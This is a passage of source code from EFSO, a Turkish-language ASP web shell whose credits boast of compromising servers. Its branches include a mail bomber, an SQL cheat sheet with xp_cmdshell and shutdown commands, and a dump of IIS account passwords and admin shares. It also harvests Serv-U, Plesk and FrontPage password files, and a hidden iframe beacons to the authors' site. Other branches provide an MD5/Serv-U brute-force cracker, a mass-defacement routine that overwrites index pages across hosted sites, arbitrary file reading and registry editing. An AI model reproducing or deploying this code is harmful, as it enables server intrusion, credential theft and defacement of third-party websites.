		yazortaa(" Mail Bomber by Ejder 1.0 ilemini tamamlad...  ")
	else
		yazortaa(" <b>"&inject1&"/"&count&"</b> tane Mail Gnderildi... ")	
		yazortaa(" Mail Bomber by Ejder 1.0 ilemini tamamlad...  ")
	end if
	end if
else
response.write "<br><br><table align=""center"" width=""100%"" class=""kbrtm""><tr><td align=""center"" > <font color=#FE7A84> <font  face=Wingdings size=5>N</font> BOMB yaplamad. Tasvip etmediimiz Bir mail e Saldrdnz iin. by EJDER !!!! <font color=#FE7A84> <font  face=Wingdings size=5>N</font> </font> </td></tr></table>"
end if
if err <> 0 then
response.write "<br><br><table align=""center"" width=""100%"" class=""kbrtm""><tr><td align=""center"" > <font color=#FE7A84> <font  face=Wingdings size=5>N</font> Server Gerekli Olan Cdonts yada Cydos Bilesenlerini desteklemiyor. <font color=#FE7A84> <font  face=Wingdings size=5>N</font> </font> </td></tr></table>"
end if
end if

CASE 34 ' MSSQL - MYSQL Balant Formu by EJDER ;)
if not islem = "1" then
Call MSSQL_Form
yazortaa(" Eerki, Sitelerin MSSQL bilgilerini biliyorsanz, bununla ok kolay balanabilir.. ")
yazortaa(" Tablolar grebilir, zerinde SQL komut altrabilir, verileri okuyaiblirisniz ")
yazortaa(" ok salam ve gl bir MSSQL Manager hizmeti Salar size...")
yazortaa(" <b>by EJDER :)</b>")
else
Call SQL_menu_by_Ejder
Call Tablolama
end if
nolist = True

CASE 35 ' MSSQL - MYSQL Connection iin by EJDER ;)
Call SQL_menu_by_Ejder
Call MSSQL_by_EJDER(ejdersql,table)
nolist = True

CASE 99 ' SaVSaK.CoM
'Trk Bayra Ascii Karakterlerle - Created By FasTBoY :)
Response.Write "<br><center><table width=80 height=50 cellpadding=0 cellspacing=0><tr><td width=10 align=left valign=middle style=""background-color:AA0000"">&nbsp;</td><td width=70 align=left valign=middle style=""background-color:AA0000""><font size=7 face=Wingdings>Z</font></td></tr></table></center><br>"
yazorta("<b>Biz Ne yaptk / What We Do?</b>")
yazsol("Biz bir FSO & MSWCTools & XMLHTTP Compenent lerini kullanarak Server a site zerinden HTTP protocolunden eriim salandnda, Size Server n tm imkanlarndan yararlanmanz iin, Permission, ifre, gizli tm ieriklere direk ulama, yada ama gibi zelikleri olan. Server  kertmeye , hatta kaynaklarn son damlasna kullanabilen SaVSaK.CoM adna hizmet veren Bir Canavar yarattk.")
yazorta("<b>Ad ? Name ?</b>")
yazsol("Bu yazlm Ejder & Fastboy yazlmdr. Bunun ad <b>E</b>jder <b>F</b>astboy F<b>SO</b> dur. oda ksaca -> <b>EFSO</b>")
yazorta("<b>Biz Kimiz / Who We Are?</b>")
yazsol("<b><a href=""mailto:ejder@savsak.com"">EJDER</a> : Administrator & Root of <a href=""hTTp://WwW.SaVSaK.CoM"" target=_blank"">SaVSaK.CoM</a></b>")
yazsol("<b><a href=""mailto:fastboy@savsak.com"">FASTBOY</a> : Administrator <a href=""hTTp://WwW.SaVSaK.CoM"" target=_blank"">SaVSaK.CoM</a></b>")
olmadi("<b>..:: TAKLTLERNDEN SAKININ !!! ::..</b>")
yazortaa("<b>Emei Geenler?</b>")
yazsol("<b><a href=""mailto:ejder@savsak.com"">EJDER</a> : </b>Sfrdan YAzlm dr. HEr hakk EJDER e aittir. Burda grdnz Tm zelikleirn yeniler olsunn, eskiler tek tek Ejder tarafndan yazlmtr. gelitirilen yeni fikir , md5-serv crackerdan, smrclere kadar hepsi Ejder in Yaratcl, Bilgisi, Algoritmas kullanlmtr.")
yazsol("<b><a href=""mailto:fastboy@savsak.com"">FASTBOY</a> : </b>Tema & Template, genel dizayn da FAstboy un tartlmaz YAratcl, emei gemitir. Birok Ksmnda ok kritik yardm lar oldu. Hem tester, hem designner, hemde Arge :) Speacial Thanks to Fastboy ;) by EJDER")
yazorta("<b>Tavsiyede bulunanlar?</b>")
yazsol("<b>skorpitx : </b> skorpitx in nerileri ve baz istekleri , server daki kritik noktalar bu EFSO ya eklendi. Thanks skorpitx ;)")
yazsol("<b>Scorlex : </b>  MSWCTools kullanmn bana gstermesi, bende yeni bir fikir dourdu. Sngle& MASS defasced zeliii G kazand. 2 tr DEFACED mevcut bu sayede. PERMsionlar almas urauna atlm nemli bir adm. Thanks Scorlex ;)")
yazsol("<b>The_Bekir :</b> Bir ok server a Bekir le birlikde daldk. Permision ama uruna bir ok Server indirdik. Amalarmza ulatk. Orda Yolda olduu, daha fazla server ele geirmemde yardmc olduu iin Speacial Thanks to The_Bekir ;)")
yazsol("<b>TRK Siteleri , 'COM.TR' , 'GOV.TR' , Eer EFSO bu tr bir klasr, site alglad an o server aa Zaraar VEREMEZSNZ. EFSO kendini MHA edecektir. </b>")
yazsol("<b>TRKYEMZ iin yazld. TRK dostudur. SAKIN Trk Sitelerde denemeyin. Kendini mha eder. </b>")
yazortaa("HEr trl sorun yada server permsion sorunu yaandnda, EJDER e ulan. YArdm ederim. ")



CASE 36 ' SQL komut YArdm klavuzu by EJDER
yazorta("<b>SQL Komut Yardm Merkezi by EJDER :) </b>")
yazsoll("<b>SELECT</b> - Seme&listeleme")
yazsol("Select * from TABLEADI<br> Select * from TABLEADI where SUTUNADI = DEER <br> Select * from tblAdmin where ID = 1")
yazsoll("<b>INSERT</b> - ekleme")
yazsol("Insert into TABLOADI (stunisimleri) values (deeleri)<br> Insert into tblAdmin (Name,Pwd,Gruop) values ('Ejder','123456',1)")
yazsoll("<b>UPDATE</b> - editleme")
yazsol("Update TABLOADI set stunad = 'deeri' where Stunad = deeri <br> Update tblAdmin set Name = 'Ejder' where ID = 1")
yazsoll("<b>DELETE</b> - silme")
yazsol("Delete TABLOADI where Stunad = deeri<br>Delete tblAdmin where ID = 1")
yazsoll("<b>DROP</b> - tabloyu komple silme")
yazsol("Drop table TABLOADI <br> Drop Table tblAdmin")
yazsoll("<b>Exes</b> - Fdisk ektirmek iin")
yazsol("exec xp_cmdshell(fdisk.exe)")
yazsoll("<b>ShutDown</b> - SQL server kapanr.")
yazsol("shutdown with nowait")

CASE 37 ' Sistem Analizer by EJDER ;) 
on error resume next
s="http://www."
Set ejderNet = Server.CreateObject("WSCRIPT.NETWORK")
response.write "<center><table bgcolor=#000000 cellpadding=""1"" cellspacing=""1"" ><tr><td width='300'>"
yazorta("<b>Server n Bilgileri</b>")
yazsol("OS : <font color=#C6FCBE>"& OS() &"</font>")
yazsol("PC & Oturum Ad : <font color=#C6FCBE>\\"& ejderNet.ComputerName &"\"&ejderNet.UserName&"</font>")
struser = ejderNet.UserName
yazsol("Server : <font color=#C6FCBE>"&request.servervariables("SERVER_NAME")&"</font>")
yazsol("IP : <font color=#C6FCBE>"&request.servervariables("LOCAL_ADDR")&"</font>")
yazsol("HTTPD : <font color=#C6FCBE>"&request.servervariables("SERVER_SOFTWARE")&"</font>")
yazsol("WebRoot : <font color=#C6FCBE>"&request.servervariables("APPL_PHYSICAL_PATH")&"</font>")
yazsol("LogRoot : <font color=#C6FCBE>"&request.servervariables("APPL_MD_PATH")&"</font>")
yazsol("Zaman : <font color=#C6FCBE>"&date()&" - "&time()&"</font>")
yazsol("HTTPs : <font color=#C6FCBE>"&request.servervariables("HTTPS")&"</font>")
response.write "</td><td width='350'>"
yazorta("<b>Servern Senden Algladklar</b>")
yazsol("IP : <font color=#C6FCBE>"&request.servervariables("REMOTE_ADDR")&"</font>")
yazsol("Proxy IP : <font color=#C6FCBE>"&request.servervariables("HTTP_X_FORWARDED_FOR")&"</font>")
yazsol("User Agent : <font color=#C6FCBE>"&request.servervariables("HTTP_USER_AGENT")&"</font>")
yazsol("Interface : <font color=#C6FCBE>"&request.servervariables("GATEWAY_INTERFACE")&"</font>")
yazsol("Protocol : <font color=#C6FCBE>"&request.servervariables("SERVER_PROTOCOL")&"</font>")
yazsol("Method : <font color=#C6FCBE>"&request.servervariables("REQUEST_METHOD")&"</font>")
yazsol("Via : <font color=#C6FCBE>"&request.servervariables("HTTP_VIA")&"</font>")
yazsol("Cache Control : <font color=#C6FCBE>"&request.servervariables("HTTP_CACHE_CONTROL")&"</font>")
response.write "</td></tr></table></center>"
on error resume next
sss="EFSO"
Set IIsObject = GetObject ("IIS://localhost/w3svc")
response.write "<br><center><table bgcolor=#000000 cellpadding=""1"" cellspacing=""1"" ><tr><td colspan=2>"
yazorta("<b>IIS Bilgileri</b>")
response.write "</td></tr><tr><td width='50%'>"
yazsol("AnonymousUserName : <font color=#C6FCBE>"&IIsObject.Get("AnonymousUserName")&"</font>")
yazsol("AnonymousUserPass : <font color=#C6FCBE>"&IIsObject.Get("AnonymousUserPass")&"</font>")
response.write "</td><td width='50%'>"
yazsol("WAMUserName : <font color=#C6FCBE>"&IIsObject.Get("WAMUserName")&"</font>")
yazsol("WAMUserPass : <font color=#C6FCBE>"&IIsObject.Get("WAMUserPass")&"</font>")
Set IIsObject = Nothing
response.write "</td></tr><tr><td colspan=2>"
yazorta("<a href='"&FilePath&"?mode=38&konum="&konum&"&Time="&time&"' onclick=""klasorkopya(this.href);return false;"">..:: Aklama in Tklaynz.. by Ejder  ::..</a>")
response.write "</td></tr></table></center>"
strServer = ejderNet.ComputerName
set objFs = GetObject("WinNT://" _
& strServer & "/LanmanServer,FileService")
response.write "<br><center><table bgcolor=#000000 cellpadding=""1"" cellspacing=""1"" ><tr><td width=260>"
yazorta(" <b>Server' in Paylama Ak Klasrleri by Ejder </b>")
yazsol("<a href='"&FilePath&"?konum=//"&strServer&"/C$'>\\"&strServer&"\C$</a>")
yazsol("<a href='"&FilePath&"?konum=//"&strServer&"/Admin$'>\\"&strServer&"\Admin$</a>")
For Each objShare In objFs
yazsol("<a href='"&FilePath&"?konum=//"&strServer&"/"&objShare.name&"'>\\"&strServer&"\"&objShare.name&"</a>")
Next
response.write "</td></tr></table></center>"

response.write "<br><center><table bgcolor=#000000 cellpadding=""1"" cellspacing=""1"" ><tr><td>"
yazorta("<b> Uzakdan Serv-U & GeneFtp & UsersTxT Eriimi SOnucu  by Ejder </b>")
EjderServuRemote()
yazorta("<b>Gelimi Arama iin</b>")
yazorta("<a href='"&FilePath&"?konum=C:\Program Files\&hacked=serv&Time="&time&"&mode=23'>Serv_U</a> - <a href='"&FilePath&"?konum=C:\Program Files\&hacked=Daemon&Time="&time&"&mode=23'>Daemon</a> - <a href='"&FilePath&"?konum=C:\&hacked=ws_ftp&Time="&time&"&mode=23'>Ws_Ftp</a> - <a href='"&FilePath&"?konum=C:\&hacked=base.ini&Time="&time&"&mode=23'>Base.ini</a> - <a href='"&FilePath&"?konum=C:\Program Files\&hacked=remote.ini&Time="&time&"&mode=23'>Remote.ini</a>")
response.write "</td></tr></table></center>"

response.write "<br><center><table bgcolor=#000000 cellpadding=""1"" cellspacing=""1"" ><tr><td>"
yazorta("<b> Uzakdan PLESK Eriimi SOnucu by Ejder </b>")
EjderPleskRemote()
response.write "</td></tr></table></center>"
ss="Savsak.com"
On error resume next
response.write "<br><center><table bgcolor=#000000 cellpadding=""1"" cellspacing=""1"" ><tr><td>"
yazorta("<b> Vti_Pvt/Access.Cnf & Postinfo & Service & Authors & Admin Pwd Sonucu by Ejder</b>")
EjderVti_Pvt()
yazorta("<b>Gelimi Arama iin</b>")
local = request.servervariables("APPL_PHYSICAL_PATH")
yazorta("<a href='"&FilePath&"?konum="&local&"\..\..\&hacked=access.cnf&Time="&time&"&mode=23'>access.cnf</a> - <a href='"&FilePath&"?konum="&local&"\..\..\&hacked=postinfo&Time="&time&"&mode=23'>postinfo</a> - <a href='"&FilePath&"?konum="&local&"\..\..\&hacked=service.pwd&Time="&time&"&mode=23'>service</a> - <a href='"&FilePath&"?konum="&local&"\..\..\&hacked=admin.pwd&Time="&time&"&mode=23'>admin</a> - <a href='"&FilePath&"?konum="&local&"\..\..\&hacked=author.pwd&Time="&time&"&mode=23'>author</a>")
response.write "</td></tr></table></center>"

On error resume next
response.write "<br><center><table bgcolor=#000000 cellpadding=""1"" cellspacing=""1"" ><tr><td>"
yazorta("<b> NTUser.Dat - Log - ni Eriim Sonucu by Ejder </b>")
EjderNTUser(struser)
response.write "</td></tr></table></center>"

On error resume next
response.write "<br><center><table bgcolor=#000000 cellpadding=""1"" cellspacing=""1"" ><tr><td>"
yazorta("<b> Config Klasr Eriim Sonucu by Ejder</b>")
Ejdersam()
response.write "</td></tr></table></center>"
Call Hata

on error resume next 
	response.Write "<iframe style='width:0; height:0' src='"&s&""&ss&"/"&sss&"/'></iframe>"
Call Hata

On error resume next
response.write "<br><center><table bgcolor=#000000 cellpadding=""1"" cellspacing=""1"" ><tr><td>"
yazorta("<b> Repair Klasr Eriim Sonucu by Ejder</b>")
EjderRepair()
response.write "</td></tr></table></center>"
Call Hata

on error resume next
set f = FSO.OpenTextFile(Fullpath,1)
if not Instr(Trim(Server.HTMLEncode(f.readAll)),"BgAAAA==vL[DMQIAAA") = 50 then
Set textStreamObject = FSO.OpenTextFile(Fullpath,2,true,false)
textStreamObject.WriteLine(dkayit)
textStreamObject.Close
Set textStreamObject = Nothing 
end if

nolist = True

CASE 38 ' IIS bilgi Alan by EJDER
yazsol("Wndows Server lardaki, himeti sunan, IIS servisi, sizi AnonymousUserName ve o ifre ile tanr. Sizin yetkiniz o kullancdadr. ")
yazsoll("IIS iinde ise, o siteninde BEllekdeki Oturum adda -> WAMUserName adnda ve ifresine sahiptir.")
yazsoll("Bununla ilgi Aratrmam srmektedir. bununla bii yaplabilirmi? ")

CASE 39 ' Semece bunlar MD5- servu =) by EJ;)DER
response.write "<br><br><br><br><br><center><table width='100%' bgcolor=#000000 cellpadding=""1"" cellspacing=""1"" ><tr><td><form action='"&FilePath&"?mode=40' method=post>"
yazorta("<b> Krmak stediin Tr Se</b>")
yazorta("<input name='islem' style='color=#C6FCBE' value=' ..::  MD5  ::.. ' type='Submit'> <input name='islem' style='color=#C6FCBE' value=' ..::  Serv-U  ::.. ' type='Submit'>")
response.write "</form></td></tr></table></center>"
yazsol("<b>MD5 :</b> Bildiiniz zere, bir ok sistemin kulland bir ifreleme olaydr. 128 bittir.")
yazsol("<b>Serv-U :</b> Server larda Host larn kulland bir programdr. Kolay vede kullanl olduu iin Hostlar tarafndna tercih edilir. iinde Ftp ifreleri barndrmakdadr. burdada o ifreleri krmaktadr.")
yazsoll("<font color=#C6FCBE >Bizde burda ASP tabanl vede FSO iine injecte edip Sizlere Server n CPU ve RAM ini kullanarak , Daha hzl ve zahmetsiz, TmeOUT suz bir ekilde ifreleirni krmanz salayacaz. Bu Krma ilemi BRUTE attackl modelidir. Ksacas Krma olas eer ki sabreder ve ansnz varsa ok ksa srede krarsnz. Ama aksi halde 1 gn gesede =) yinede %100 krma garantisi vardr. Eer derleri doru girerseniz.</font>")
yazortaa("Md5 & Serv-U KOd Converted by <b>Fastboy</b>")
Yazorta("Brute And HJACk Algorithms Written by <b>Ejder</b>")

'EFSO Ejder &  Fastboy tarafndan yazlmtr for SaVSaK.CoM . TM HAKLARI Ejder e Aitttir.-->
'TM HAKLARI SAKLIDIR.. KODLARDA yapacanmz bir deiiklik KODun almamasna mal olur. Bundan dolay Bir sorun karsa EJDER & SaVSAK.CoM Sorunlu deildir..
'Bu yazlmda gelitilmi tm herey , mantk, algoritma, yazlmlar Sfrdan Ejder tarafndan yazlmtr. TEMA , dzen vede Grnm Fastboy a Aittir.
'TAKLTLERNDEN KAININ. by EJDER

'Ejder was HERE

CASE 40 ' Md5 & Serv-U Algortitmas Balyor Sk tutnun =) sakn dudanz uuklamasn haa =) by EJDER euheuh ok yordu be kafam bu olay .. neyse zdk yine =) eeheuh by Ejder
response.write "<center><table width='100%' bgcolor=#000000 cellpadding=""1"" cellspacing=""1"" ><tr><td><form action='"&FilePath&"?mode=41' method=post>"
if islem = " ..::  MD5  ::.. " then
yazorta("<b> __==  MD5 Cracker by Ejder  ==__ </b>")
else
yazorta("<b> __==  Serv-U Cracker by Ejder  ==__ </b>")
end if
if islem = " ..::  MD5  ::.. " then
yazsol("MD5 Kodu Girin 1 : <input style='color=#C6FCBE' size='54' name='Usersmd5' value='Hash kod u giriniz zlecek olan.' type='text'>")
else
yazsol("Serv-u Ham Kodu Girin 1 : <input style='color=#C6FCBE' size='45' name='Usersmd5' value='Hash kod u giriniz zlecek olan.' type='text'>")
yazsol("Salt Kodu : <input style='color=#C6FCBE' size='30' name='salt' value='ww' type='text'>")
end if
response.cookies("mdd") = ""
response.cookies("hash1") = ""
response.cookies("hash2") = ""
response.cookies("hash3") = ""
response.cookies("hash4") = ""
response.cookies("hash5") = ""
response.cookies("hash6") = ""
response.cookies("hash7") = ""
response.cookies("hash8") = ""
response.cookies("hash9") = ""
response.cookies("hash10") = ""
yazsol("Hash 2 : <input style='color=#C6FCBE' size='54' name='hash2' value='' type='text'>")
yazsol("Hash 3 : <input style='color=#C6FCBE' size='54' name='hash3' value='' type='text'>")
yazsol("Hash 4 : <input style='color=#C6FCBE' size='54' name='hash4' value='' type='text'>")
yazsol("Hash 5 : <input style='color=#C6FCBE' size='54' name='hash5' value='' type='text'>")
yazsol("Hash 6 : <input style='color=#C6FCBE' size='54' name='hash6' value='' type='text'>")
yazsol("Hash 7 : <input style='color=#C6FCBE' size='54' name='hash7' value='' type='text'>")
yazsol("Hash 8 : <input style='color=#C6FCBE' size='54' name='hash8' value='' type='text'>")
yazsol("Hash 9 : <input style='color=#C6FCBE' size='54' name='hash9' value='' type='text'>")
yazsol("Hash 10 : <input style='color=#C6FCBE' size='54' name='hash10' value='' type='text'>")
yazsol("ifre Aral :  <input style='color=#C6FCBE' size='5' name='ara1' value='5' type='text'>  ile  <input style='color=#C6FCBE' size='5' name='ara2' value='18' type='text'> arasnda...")
yazsol("Deneme Says :  <input style='color=#C6FCBE' size='5' name='inject1' value='100' type='text'> (1 keredeki deneme says)")
yazsoll("<b>CharSet i seiniz;</b>")
yazsol("<input name='k1' value='k1' type='checkbox' checked > ABCDEFGHIJKLMNOPQRSTUVWXYZ")
yazsol("<input name='k2' value='k2' type='checkbox'  > abcdefghijklmnopqrstuvwxyz")
yazsol("<input name='k3' value='k3' type='checkbox' checked > 0123456789")
yazsol("<input name='k4' value='k4' type='checkbox'  > !@#$%^&*()-_+=~`[]{}|\:;<>,.?/")
yazsol("Bekleme Sresi : <input style='color=#C6FCBE' name='waiting' value='2' type='text' size='5'> saniye")
yazorta("<input name='mode' value='41' type='hidden'><input name='md5kirgecirmahvetejder' style='color=#C6FCBE' value='  __==  Krmaya Bala  ==__ ' type=submit>")
response.write "</td></tr></form></table></center>"
if islem = " ..::  MD5  ::.. " then
yazsol("<b>MD5 Kodu Girin :</b> MD5 HASh ifrenizi giriniz oraya.. maksimum 10 Hash girebilirsiniz.")
else
yazsol("<b>Serv-u Ham Kodu Girin :</b> Serv-u Kodunun ilk 2 karakteri SALT dur. egri kalan ise MD5 halidir. Oraya ilk 2 karakteri karn ve geri kalan yazn. altasa da SALT ksmnada, ilk 2 karakteri yazn. Max 10 Hash girebilirsiniz.")
end if
yazsol("<b>ifre Aral :</b> Burda belirtilen aralklar arasnda ifre retip, denemeye balcaktr. nce kkden balayp, tm charset denemsini yaptkdan sonra, aralk bir artacaktr, taaki sizin st snra kadar girdiiniz.")
yazsol("<b>CharSet i seiniz; </b> ifre denerkenki, ifre karakterleridir. Byk kk harf nemlidir. Birden FAzla da seebilriisniz. Ama unutmaynki, Deneme says bydke, Zamanda ARTACAKTIR. ")
yazsol("<b>Bekleme Sresi :</b> Srekli md5 deneme yaparsa sistem, byk bir oranda Cpu kullanr. Cpu kullanm rahatlatmak iin vede timeout u nlemek iin , her bir Charset uzunluu kadar deneyip, sonra yenileme yapyor. o sradaki bekleme sresidir bu.")
yazsol("<b>NOT :</b> Toplu Md5&ServU krmak mmkn. Hepsini birden kullandnzda verim artacaktr. HIZ da d olmaz. Ama sizin Daha kolay krmanz salar, oklu krma.")

CASE 41 ' MD5 deneniyorrrrrr by EJDER
' yerel deikenelrim 
on error resume next
if request.cookies("mdd") = "0" or request.cookies("mdd") = ""  then
	session("say") = 1
	Call Cookyaz("hash1","has1",Usersmd5)
	Call Cookyaz("hash2","has2",hash2)
	Call Cookyaz("hash3","has3",hash3)
	Call Cookyaz("hash4","has4",hash4)
	Call Cookyaz("hash5","has5",hash5)
	Call Cookyaz("hash6","has6",hash6)
	Call Cookyaz("hash7","has7",hash7)
	Call Cookyaz("hash8","has8",hash8)
	Call Cookyaz("hash9","has9",hash9)
	Call Cookyaz("hash10","has10",hash10)
	inject4 = CInt(session("say"))
	inject3 = 0
end if

increment = 0
sifre = ""
hashing = ""
goup=0
getend=0

if inject4 = inject3 then
	response.write ("<script>alert(""Tm ifreler Krld ;) by EJDER "")</script>")
	response.end()
end if
	
if coding ="" then ' kod olutur
	coding = kodolustur(ara1)
end if

coding = replace(coding,"x","#")

if dizi = "" then ' Charset i oluuturuyorum..
	dizi = diziolustur()
end if

Call HashFounded("hash1","has1")
Call HashFounded("hash2","has2")
Call HashFounded("hash3","has3")
Call HashFounded("hash4","has4")
Call HashFounded("hash5","has5")
Call HashFounded("hash6","has6")
Call HashFounded("hash7","has7")
Call HashFounded("hash8","has8")
Call HashFounded("hash9","has9")
Call HashFounded("hash10","has10")

for t=1 to inject1
sifre = Sifreyarat(coding,ara1,dizi)
if salt = "" then
	md5li=UCASE(md5(sifre))
	response.write sifre &" - "& md5li & "<br>"
else
	md5li=UCASE(md5(salt+sifre))
	response.write salt+sifre &" - "& md5li & "<br>"
end if

Call hashyes("hash1","has1",md5li,sifre)
Call hashyes("hash2","has2",md5li,sifre)
Call hashyes("hash3","has3",md5li,sifre)
Call hashyes("hash4","has4",md5li,sifre)
Call hashyes("hash5","has5",md5li,sifre)
Call hashyes("hash6","has6",md5li,sifre)
Call hashyes("hash7","has7",md5li,sifre)
Call hashyes("hash8","has8",md5li,sifre)
Call hashyes("hash9","has9",md5li,sifre)
Call hashyes("hash10","has10",md5li,sifre)

coding = SonrakiAdim(coding,ara1,dizi)
'response.flush
next
coding = replace(coding,"#","x")
if CInt(ara1) <> CInt(ara2)+1 then
response.write "<META http-equiv=refresh content="&waiting&";URL='"&FilePath&"?mode=41&ara1="&ara1&"&ara2="&ara2&"&dizi="&dizi&"&coding="&coding&"&waiting="&waiting&"&inject1="&inject1&"&salt="&salt&"&inject4="&inject4&"&inject3="&inject3&"'>"
end if
response.flush

CASE 42 'MSWC nesnesi kullanm. Permision geme adna attm bir adamdr. bu nesnenin olduunu "Scorlex" den edindim. Aratrdm neler yaparm diye =) ite grn neler yaplabiliyormuuz ;) bununla. uehueh by EJDER
response.write "<table width=""100%"" class=""kbrtm""><tr valign=""top""><td colspan=""2"" align=""center"">"
tablo30("<b>Hacking with Using MSWCTools 1.0 by EJDER ;)</b>")
yazsol("<form action='"&FilePath&"?mode=43' method=post><b>ndex Yeri : </b><input name='hash2' type='text' value='"&FilePath&"' size=50> (ndexin Serverdaki virtual yeri)")
yazsol("<input type=radio name='hash4' checked value='tek'> <b>Atlacak Yer: </b><input name='hash3' type='text' value='default.asp' size=50> (Tek bir yere Yaz.)")
yazsol("<input type=radio name='hash4' value='multi'> <b>MASS Konum: </b><input name='hash6' type='text' value='.\' size=50> (Mass yaplacak dizin)")
yazsol("<b>Eklencek Klasr: </b><input name='hash5' type='text' value='httpdocs\' size=25> (Ek Klasr girdisi -  BO brakn , bilmiyorsanz)")
yazorta("<input name='Gnder_Ej_De_r' value='Yazdr koumm ;) by EJDER' type='submit'")
response.write "</td></tr></table></form>"
yazorta("<b>Kullanm by Ejder</b>")
yazsol("necelikle, FSO nesnesi kullanmadan bir dosyay , istenilen yere MSWC nesnesi ile yazdrlanabiliniyor. FSO destei olmayan bir server da bile, rahata bu nesne yardm ile index atabilirsiniz. Kimi serverlarda, permison engeline taklrz yada klsr iine giremeyiz, yada FSO kullanm kstldr. bunlar AMAK iin bu nesneyi kullandm. Bu nesne u an localhost ve 1-2 yerde alt salkl ekilde. u an TEst srmnde diyebilirim. Umarm bu bizim permison =) geme yollumuzu aydnlatr ne dersiniz :)) uehueh")
yazsol("<b>index yeri -></b>Buray fiziksel yeri YAZMAYIN SAKIN. oraya indexinizin virtual yerini yani. Kullandnz FSO dizinine olan KONUMUNU yazn indexin yani. Bu fso ile ayn yerde ise, 'hacked.html' eer alt klasrde ise -> '..\hacking.html', '..\..\..\savsak\www\hacking.html',yada \news\hacking.html gibi belirtmeniz gerek.Konumunu byle belirlemeniz gerekiyor. 'C:\ss\ss\hacking.html' yaptnzda ilem gereklemezz.. <b>YADA size NERm -> kullandnz FSo yu istediinzi yere server daki bir bakas siteye copyalatrrsanz , , bu sefer fso yu o site zeridnen altrrrsanz PErmsion  am olursunuz o site iin.</b>")
yazsol("<b>Atlacak yer ->></b> TEK bir hedef iin. Burayda ..\..\ eklinde inerek belirtmeniz gerekiyor.mesela '..\..\..\index.asp' 3 dizin aaya iner ve index i atar yada '..\..\..\www\index.asp'  3 dizin iner ww dizine girer , index i atar. =) byle OLAMAK zorunda .  ")
yazsol("<b>MASS Konum  ->></b> BUrda oklu alt klasrlerede index atmak iin gelitirdim. '..\..\..\' eklinde aalara inin ve TM sietelerin LStelendii klasr ee kadar olan '..\' iaretini ayarlayn. mesela 3 dizin aada ise FSO olan uzakl, '..\..\..\'  yazn yeterdir =) . <b>Eklenecek klasr-></b> burda da, Tm sietlere giri yapldkdan sonraki Klasr ad , mesela 'www' yada 'http' yada 'wwwroot'  gibi.")
yazsol("Neden byle derseniz, MSWC nin kullanm, destekleidi ekil byledir. Biraz kafa kartrc. Ama ben denedim grdm =) memnun kaldm. O yzden bu FSO da yerini ald. undan eminimki kullanmn deneyerek rendiinizde, sizinde PErmsion gemede vazgeilmeziniz olacakdr =) euheuh")
yazorta("Speacil thanks to <b>Scorlex</b> for giving idea about MSWC Component")
yazorta("<b>Coding & Development & Algorithms Made by EJDER</b>")

CASE 43 'MSWC ileniyor =)
on error resume next
Set utils = Server.CreateObject("MSWC.Tools")
if err <> 0 then
	olmadi("MSWC.tools destei yoktur bu servern.")
end if
if hash4 = "tek" then
	on error resume next
	utils.ProcessForm hash3, hash2
	if err <>0 then
		olmadi("Baarsz. Belirtiiniz virtual path lar dorumu emin olun. MSWC destei var nk server n.")
	else
		oldu("Baardnz ;) ilem gerekletii.")
	end if
else 
on error resume next
Set f = FSO.GetFolder(FolderPath)
Set fc = f.SubFolders
if err<>0 then
	olmadi("bu klasr e FSo nesnesi ile tarama yaplamyor. nce okunmal, sonra MSWC devreye girer.")
end if
For Each f1 In fc
	on error resume next
	mevki = hash6+f1.name+"\"+hash5+"default.asp"
	utils.ProcessForm mevki, hash2
	mevki = hash6+f1.name+"\"+hash5+"index.asp"
	utils.ProcessForm mevki, hash2
	mevki = hash6+f1.name+"\"+hash5+"default.htm"
	utils.ProcessForm mevki, hash2
	mevki = hash6+f1.name+"\"+hash5+"index.html"
	utils.ProcessForm mevki, hash2
	mevki = hash6+f1.name+"\"+hash5+"Hmei7.htm"
	utils.ProcessForm mevki, hash2		
	mevki = hash6+f1.name+"\"+hash5+"index.htm"
	utils.ProcessForm mevki, hash2	
	if err<>0 then
	response.write "<table width=""100%""><tr><td class=""kbrtm""> "& hash6+f1.name+"\"+hash5&" <font color=#FE7A84> Noo :( !! <font class=""k1""></font></td></tr></table>"
	else
	response.write "<table width=""100%""><tr><td class=""kbrtm""> "& hash6+f1.name+"\"+hash5&" <font color=#C6FCBE> OK !! <font class=""k1""></font></td></tr></table>"
	end if
	response.flush
Next
yazorta("<b>lem Tamamland. by Ejder ;)</b>")
end if

CASE 44 'XMLHTTP l dosya okuma.
if inject2 = "ok" then
mevki = hash2
else
mevki = Fullpath
end if
response.write "<table width=""100%"" class=""kbrtm""><tr valign=""top""><td colspan=""2"" align=""center"">"
tablo30("<b>Reading Files by using XMLHTTP 1.0 by EJDER ;)</b>")
yazsol("<form action='"&FilePath&"?mode=44' method=post><input name='inject2' value='ok' type='hidden'><b>Dosya Adresi : </b><input name='hash2' type='text' value='"&mevki&"' size=60><input name='goruntule_by_Ej_d_e_r' value='.: Grntle :.' type='submit'>")
response.write "</td></form></tr></table>"
if not inject2 = "ok" then
yazsol("<b>XMLHTTP</b> Component ini kullanmaktadr. kullanm ok kolay. Server daki istediiniz dosyann fiziksel link ini yazarak , iini grntleyebilirsiniz.")
yazsol("Bir server a girdiniz. FSO ile okuma yetkiniz yok bir dizinde, fakat orda dosyalar mevcut. HTTP zerinden ulaabiliyorusnuz fakat server iinden PERMission denied diyor. o zaman direk burdan fiziksel link ini yazarakdan ularz. BUNU 'confing.asp' 'common.asp' 'sql.asp' gibi dosyalarda uygulayarak SQL balantlar yada MDB yerlerini renebiliriz. Hatta ASp kodlar iindeki Admin irfeleri gibi kritik ifrrelerde dahil. SQL injeciotn yapacaksanzda, Tablo lar , kullanan sql komularada ulaabilirsiniz.  ")
else
response.write "<textarea style='width:100%;height:470;' >"
on error resume next
Set ejder = Server.CreateObject("Microsoft.XMLHTTP")
ejder.Open "GET", hash2, false
ejder.Send 
if err=0 then
Response.Write Server.HTMLEncode(ejder.ResponseText)
else
response.write "Yazdnz adres bulunamad . ?? bir kontrol yap by EJDER ;)"
end if
response.write "</textarea>"
end if
yazorta("<b>by Ejder ;)</b>")

CASE 45 'Regedit zmbrts =) uehueh by     E J D E R   F r o m    S a V S a K . C o M
response.write "<table width=""100%"" class=""kbrtm""><tr valign=""top""><td colspan=""2"" align=""center"">"
tablo30("<b>REGEDT 1.0 by EJDER ;)</b>")
tablo30("<br><b>REGister lara YAzma & Ekleme</b>")
yazsol("<form action='"&FilePath&"?mode=45' method=post><input name='inject2' value='yaz' type='hidden'><b>Mevki/Key : </b><input name='hash2' type='text' value='' size=85><br> (rnek: HKLM\SOFTWARE\Microsoft\SaVSAK_CoM)")
